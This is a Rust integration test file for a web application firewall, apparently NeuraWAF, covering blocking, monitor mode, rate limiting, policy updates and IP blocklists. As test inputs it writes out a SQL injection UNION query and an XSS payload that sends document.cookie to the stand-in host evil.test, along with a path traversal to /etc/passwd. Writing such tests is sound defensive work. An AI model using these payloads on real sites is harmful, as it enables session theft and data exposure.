use std::net::SocketAddr;

use axum::routing::{get, post};
use axum::{Json, Router};
use neurawaf_core::config::{RateLimitConfig, WafConfig, WafMode};
use neurawaf_proxy::{build_router, AppState};
use serde_json::{json, Value};
use tokio::net::TcpListener;

async fn spawn_mock_upstream() -> SocketAddr {
    let app = Router::new()
        .route(
            "/api/hello",
            get(|| async { Json(json!({ "message": "hello from upstream" })) }),
        )
        .route(
            "/api/echo",
            post(|body: String| async move { Json(json!({ "received": body })) }),
        )
        .fallback(|| async { Json(json!({ "ok": true })) });

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    addr
}

async fn spawn_waf(mut config: WafConfig) -> SocketAddr {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    config.server.listen_addr = addr.to_string();

    let state = AppState::from_config(config).unwrap();
    let router = build_router(state);

    tokio::spawn(async move {
        axum::serve(
            listener,
            router.into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await
        .unwrap();
    });
    addr
}

#[tokio::test]
async fn forwards_benign_requests_and_blocks_attacks() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = WafConfig::default();
    cfg.server.upstream_url = format!("http://{upstream}");
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();

    // 1. Health endpoint
    let health: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/health"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(health["status"], "ok");
    assert_eq!(health["service"], "neurawaf");

    // 2. Benign GET forwarded cleanly
    let ok_resp = client
        .get(format!("http://{waf_addr}/api/hello?lang=en"))
        .send()
        .await
        .unwrap();
    assert_eq!(ok_resp.status(), reqwest::StatusCode::OK);
    assert!(ok_resp.headers().contains_key("x-neurawaf-request-id"));
    assert_eq!(
        ok_resp.headers().get("x-neurawaf-decision").unwrap(),
        "allow"
    );
    let body: Value = ok_resp.json().await.unwrap();
    assert_eq!(body["message"], "hello from upstream");

    // 3. SQL injection query blocked with 403
    let sqli_resp = client
        .get(format!(
            "http://{waf_addr}/api/hello?id=1%27%20UNION%20SELECT%20username%20FROM%20information_schema.tables--"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(sqli_resp.status(), reqwest::StatusCode::FORBIDDEN);
    let sqli_json: Value = sqli_resp.json().await.unwrap();
    assert_eq!(sqli_json["error"], "blocked_by_neurawaf");

    // 4. XSS payload in POST body blocked with 403
    let xss_resp = client
        .post(format!("http://{waf_addr}/api/echo"))
        .body("<script>fetch('https://evil.test/?c='+document.cookie)</script>")
        .send()
        .await
        .unwrap();
    assert_eq!(xss_resp.status(), reqwest::StatusCode::FORBIDDEN);

    // 5. Path traversal blocked with 403
    let pt_resp = client
        .get(format!("http://{waf_addr}/files/../../etc/passwd"))
        .send()
        .await
        .unwrap();
    assert_eq!(pt_resp.status(), reqwest::StatusCode::FORBIDDEN);

    // 6. Metrics & live events reflect exact counts
    let metrics: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/metrics"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(metrics["total_requests"], 4);
    assert_eq!(metrics["allowed_requests"], 1);
    assert_eq!(metrics["blocked_requests"], 3);

    let blocked_events: Value = client
        .get(format!(
            "http://{waf_addr}/__neurawaf/api/events?decision=block"
        ))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(blocked_events.as_array().unwrap().len(), 3);
}

#[tokio::test]
async fn monitor_mode_flags_without_blocking() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = WafConfig::default();
    cfg.server.upstream_url = format!("http://{upstream}");
    cfg.policy.mode = WafMode::Monitor;
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();
    let resp = client
        .get(format!(
            "http://{waf_addr}/api/hello?q=%3Cscript%3Ealert(1)%3C/script%3E"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), reqwest::StatusCode::OK);
    assert_eq!(
        resp.headers().get("x-neurawaf-decision").unwrap(),
        "monitor_flag"
    );

    let metrics: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/metrics"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(metrics["monitored_flags"], 1);
    assert_eq!(metrics["blocked_requests"], 0);
}

#[tokio::test]
async fn enforces_rate_limiting() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = WafConfig::default();
    cfg.server.upstream_url = format!("http://{upstream}");
    cfg.rate_limit = RateLimitConfig {
        enabled: true,
        requests_per_window: 2,
        window_secs: 60,
    };
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();
    for _ in 0..2 {
        let resp = client
            .get(format!("http://{waf_addr}/api/hello"))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::OK);
    }

    let limited = client
        .get(format!("http://{waf_addr}/api/hello"))
        .send()
        .await
        .unwrap();
    assert_eq!(limited.status(), reqwest::StatusCode::TOO_MANY_REQUESTS);
    assert!(limited.headers().contains_key("retry-after"));
}

#[tokio::test]
async fn control_panel_assets_policy_updates_ip_lists_and_playground() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = WafConfig::default();
    cfg.server.upstream_url = format!("http://{upstream}");
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();

    // 1. Embedded Web Control Panel assets served cleanly
    let html_resp = client
        .get(format!("http://{waf_addr}/__neurawaf/"))
        .send()
        .await
        .unwrap();
    assert_eq!(html_resp.status(), reqwest::StatusCode::OK);
    assert!(html_resp
        .headers()
        .get("content-type")
        .unwrap()
        .to_str()
        .unwrap()
        .contains("text/html"));
    let html = html_resp.text().await.unwrap();
    assert!(html.contains("NeuraWAF"));

    let css_resp = client
        .get(format!("http://{waf_addr}/__neurawaf/styles.css"))
        .send()
        .await
        .unwrap();
    assert_eq!(css_resp.status(), reqwest::StatusCode::OK);

    let js_resp = client
        .get(format!("http://{waf_addr}/__neurawaf/app.js"))
        .send()
        .await
        .unwrap();
    assert_eq!(js_resp.status(), reqwest::StatusCode::OK);

    let overview: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/api/overview"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(overview["health"]["status"], "ok");
    assert!(overview["metrics"].is_object());
    assert!(overview["policy"].is_object());
    assert!(overview["ip_lists"].is_object());

    // 2. Dry-run Threat Playground inspects SQLi without affecting traffic counters
    let verdict: Value = client
        .post(format!("http://{waf_addr}/__neurawaf/api/inspect"))
        .json(&json!({
            "method": "GET",
            "path": "/search",
            "query": "q=' UNION SELECT password FROM information_schema.tables -- "
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(verdict["decision"], "block");
    assert!(verdict["combined_score"].as_f64().unwrap() >= 0.85);

    // 3. Live policy update toggles mode from block -> monitor at runtime
    let update_resp = client
        .put(format!("http://{waf_addr}/__neurawaf/api/policy"))
        .json(&json!({
            "mode": "monitor",
            "block_threshold": 0.65,
            "rule_weight": 0.65,
            "ai_weight": 0.35
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(update_resp.status(), reqwest::StatusCode::OK);

    let probe_after_monitor = client
        .get(format!(
            "http://{waf_addr}/api/hello?q=%3Cscript%3Ealert(1)%3C/script%3E"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(probe_after_monitor.status(), reqwest::StatusCode::OK);
    assert_eq!(
        probe_after_monitor
            .headers()
            .get("x-neurawaf-decision")
            .unwrap(),
        "monitor_flag"
    );

    // 4. Runtime IP blocklist blocks and unblocks an IP immediately
    let block_ip_resp = client
        .post(format!("http://{waf_addr}/__neurawaf/api/ip-lists"))
        .json(&json!({ "ip": "203.0.113.9", "list": "blocklist" }))
        .send()
        .await
        .unwrap();
    assert_eq!(block_ip_resp.status(), reqwest::StatusCode::OK);

    let denied = client
        .get(format!("http://{waf_addr}/api/hello"))
        .header("x-forwarded-for", "203.0.113.9")
        .send()
        .await
        .unwrap();
    assert_eq!(denied.status(), reqwest::StatusCode::FORBIDDEN);

    let unblock_resp = client
        .delete(format!("http://{waf_addr}/__neurawaf/api/ip-lists"))
        .json(&json!({ "ip": "203.0.113.9", "list": "blocklist" }))
        .send()
        .await
        .unwrap();
    assert_eq!(unblock_resp.status(), reqwest::StatusCode::OK);

    let allowed_again = client
        .get(format!("http://{waf_addr}/api/hello"))
        .header("x-forwarded-for", "203.0.113.9")
        .send()
        .await
        .unwrap();
    assert_eq!(allowed_again.status(), reqwest::StatusCode::OK);
}
